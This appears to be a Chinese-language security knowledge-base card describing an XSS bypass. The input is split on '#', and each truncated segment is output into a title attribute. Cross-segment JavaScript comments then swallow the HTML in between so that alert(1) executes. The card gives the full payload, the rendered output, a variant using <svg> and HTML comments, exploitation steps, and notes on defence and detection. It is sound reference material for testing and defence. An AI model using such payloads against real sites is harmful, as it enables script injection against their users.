---
id: web-generic-xss-length-limited-split-output-js-comment-stitch
title: '多输出点限长分片 + 注释吸收拼接：每段仅 12/15 字符，借 # 拆段输出到多个 <p title>，用 <script>/* … */ 跨段块注释吞掉 HTML 再拼出 alert(1)'
type: scenario
domain: web
path: web/generic/xss
technique: length-limited-split-output-js-comment-stitch
tags:
- xss
- filter-bypass
- length-limit
- split-output
- comment-stitch
- js-comment
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1343
  verified_at: '2026-12-17T03:28:43+08:00'
  notes: 已对照原文 12 字符与 15 字符两种限长模板及 payload 核对：split(#) + slice 截断 + p.title 模板、四段分片均为 12 字符内且输出形态与原文一致（原 payload 为 prompt(1)，卡内改为 alert(1)）；15 字符且 * 被删时改用 svg+HTML 注释的变体与原文描述一致。原文未写受影响版本，未设 affected_versions 正确。无来源字段，无平台/赛事名。
url: /docs/web/generic/xss/web-generic-xss-length-limited-split-output-js-comment-stitch/
draft: false
kb_aliases:
- 限长分片 注释拼接 XSS
- 多输出点 块注释 拼接
- 12 字符 分片 XSS
- '# 拆分 多段 注释'
- title 属性 跨段 注释
---

## 一句话结论

当同一个输入被 `split('#')` 拆成多段、每段截断到 12（或 15）字符后分别输出到多个属性（如 `<p title="...">`）时，可用 `#` 分片把 payload 切碎再利用跨段注释把中间的 HTML 吞掉：片段 `"><script>/*`、`*/alert(/*`、`*/1)/*`、`*/</script>` 会输出成 `<p title=""><script>/*"></p>` … 等四行，JS 块注释 `/*...*/` 跨越多行 HTML 把 `"></p><p class="comment" title="` 全部吸收，最终执行 `alert(1)`。

## 原理

- **逐段限长输出**：典型代码 `segments = input.split('#'); return segments.map(t => '<p class="comment" title="' + t.slice(0, 12) + '"></p>').join('\n')`——单个片段塞不下完成闭合 + 脚本的完整 payload，但同一输入被拆成任意多段并原样拼进页面。
- **第一段闭合并开块注释**：`"><script>/*` 跳出 `title` 属性并打开 `<script>`，末尾的 `/*` 开始 JS 块注释。
- **后续段先关注释再开注释**：每段以 `*/` 开头关闭上一段的块注释，写一小段 JS 代码后再以 `/*` 重新打开块注释——中间那段 HTML（`"></p>\n<p class="comment" title="`）就落在块注释里被 JS 忽略。
- **最后一段收尾**：`*/</script>` 关闭注释并闭合 `script` 标签。
- **`#` 的作用**：`split('#')` 让攻击者用 `#` 在 12 字符处「重新开局」；每个分片被 `slice` 截断，但 `#` 也随 split 消失不会进入输出。
- **变体（15 字符 + `*` 被过滤）**：当每段 15 字符且 `*` 被删除时，`/* */` 不能用，改为 `<svg><script><!--` 与 `-->`（脚本数据里 HTML 注释仍被当作注释/可跨段），并配合多段 `#` 分片把中间 HTML 注释掉。

## 触发条件

- 输入按分隔符（如 `#`）拆成多段、每段被截断到固定长度后，分别输出到相同结构的属性/文本中（重复输出点）。
- 输出未做 HTML 转义（或能 `">` 闭合属性），且页面允许 `<script>` 标签或可在 script 上下文内拼接。
- 分片之间插入的模板 HTML 恰好可被 JS 块注释（`/*…*/`）吞掉；`*` 不被过滤（否则用 `<!--`/`-->` 变体）。

## 利用步骤

1. 确认代码 `split('#')` + `slice(0, N)` + 每段进属性输出的模板，计算每段可用字符数（12 或 15）。
2. 按 N 把 payload 切块，使每块不超过 N 且构成合法的 JS 注释/代码交替：`"><script>/*`、`*/alert(/*`、`*/1)/*`、`*/</script>`。
3. 用 `#` 连接：`"><script>/*#*/alert(/*#*/1)/*#*/</script>`，提交后观察输出。
4. 页面输出四行 `<p class="comment" title="..."></p>`；浏览器解析到 `<script>/* ... */`，JS 实际执行 `alert(1)`。
5. 若每段上限 15 且 `*` 被删，改用 `<svg><script><!--`、`-->alert(1)<!--`、`-->` 之类的 HTML 注释分片。

## PoC

```text
payload: "><script>/*#*/alert(/*#*/1)/*#*/</script>
```

```html
<!-- 输出（每段 12 字符，join('\n')） -->
<p class="comment" title=""><script>/*"></p>
<p class="comment" title="*/alert(/*"></p>
<p class="comment" title="*/1)/*"></p>
<p class="comment" title="*/</script>"></p>

<!-- 浏览器等价：<script>/* "></p> ... */alert(/* "></p> ... */1)/* "></p> ... */</script> -->
```

## 变体与关联

- 变体：每段 15 字符且 `*` 被过滤时用 `<svg><script><!-- ... -->` 跨段 HTML 注释（`<svg>` 内 script 的解析配合 `<!--`/`-->`）；以及把 `alert(1)` 拆成更多段、用 `#` 拆出超过 4 段。
- 关联：[[web-generic-xss-multi-point-eval-variable-relay]]（多输出点限长 + 变量中转）、[[web-generic-xss-split-script-end-tag-across-params-filter-bypass]]（跨参数拆分过滤）、[[web-generic-xss-keyword-tag-split-blacklist-order]]（拆分重组）、[[web-generic-xss-html-comment-close-bang-bypass]]。
- 边界：每段长度必须够放下 `"><script>/*`（12 字符刚好）；若 slice 后按属性转义（`"`→`&quot;`）则不成立；若输出不在可执行上下文（有 CSP / 纯文本）也无效。

## 检测与防御

- 防御：参数化/白名单渲染，不把用户输入拼进 HTML 属性；限长应先做完整校验再转义，而非截断后直接拼；对 `title` 属性值一律 HTML 属性转义（`"`→`&quot;`、`<`→`&lt;`）。
- 检测：审计 `split('#')` + `slice(0,N)` + 属性模板拼接这类代码；日志中关注含 `#` 与 `<script>`/`/*`/`-->` 的分段参数。

